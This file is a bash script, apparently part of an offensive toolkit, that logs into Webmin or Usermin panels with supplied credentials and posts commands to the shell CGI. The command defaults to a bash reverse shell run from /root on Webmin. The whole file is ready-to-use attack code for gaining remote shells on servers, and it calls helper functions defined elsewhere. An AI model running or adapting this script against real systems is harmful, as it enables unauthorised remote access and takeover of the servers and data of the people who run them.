#!/bin/bash
SCRIPTDIR=$(dirname "${BASH_SOURCE[0]}")


login_webmin_generic() {
    if [[ -z $cookie_jar ]]; then
        cookie_jar="webmin_cookie.txt"
        echo "Cookie jar not provided, using default $cookie_jar"
    fi
    local encoded_password
    if [[ $password == *"&"* ]]; then
        encoded_password=$(urlencode "$password")
    else
        encoded_password="$password"
    fi    
    response=$(curl -k -L -b $cookie_jar -c $cookie_jar -s ${target_url}/session_login.cgi $proxy_option)
    response=$(curl -k -L -b $cookie_jar -c $cookie_jar -s ${target_url}/session_login.cgi \
        -d "user=$username&pass=$encoded_password" $proxy_option)
    if [[ -z $response ]]; then
        echo "No response received from the server, assume login failed"
        return 1
    fi
    if [[ $response == *"Command"* ]]; then
        echo "Login successful with $username:$password"
        return 0
    else
        echo "Login failed with $username:$password"
        return 1
    fi

}

run_webmin_shell_generic() {
    if [[ -z $cmd ]]; then
        cmd=$(get_bash_reverse_shell)
    fi
    if [[ -z $webmin_pwd ]]; then
        webmin_pwd="/root"
    fi
    local webmin_command="$cmd"
    response=$(curl -k -b $cookie_jar -c $cookie_jar -s $target_url/shell/index.cgi \
        -H "Referer: $target_url/shell/index.cgi?xnavigation=1" \
        -F "pwd=$webmin_pwd" \
        -F "cmd=$webmin_command" $proxy_option)
    if [[ -z $response ]]; then
        echo "No response received from the server, assume command execution failed"
        return 1
    fi    
}

login_webmin() {
     if [[ -z $target_url ]]; then
        target_url="https://$ip:10000"
        echo "Target URL not provided, using default $target_url"
    fi
    login_webmin_generic
}

login_usermin() {
     if [[ -z $target_url ]]; then
        target_url="https://$ip:20000"
        echo "Target URL not provided, using default $target_url"
    fi
    login_webmin_generic
}

run_webmin_shell() {
    webmin_pwd="/root"
    run_webmin_shell_generic
}

run_usermin_shell() {
    webmin_pwd="/home/$username"
    run_webmin_shell_generic
}

perform_webmin_shell() {
    if ! login_webmin; then
        echo "Login failed, cannot access Webmin shell"
        return 1
    fi
    if ! run_webmin_shell; then
        echo "Failed to execute command in Webmin shell"
        return 1
    fi
}

perform_usermin_shell() {
    if ! login_usermin; then
        echo "Login failed, cannot access Usermin shell"
        return 1
    fi
    if ! run_usermin_shell; then
        echo "Failed to execute command in Usermin shell"
        return 1
    fi
}
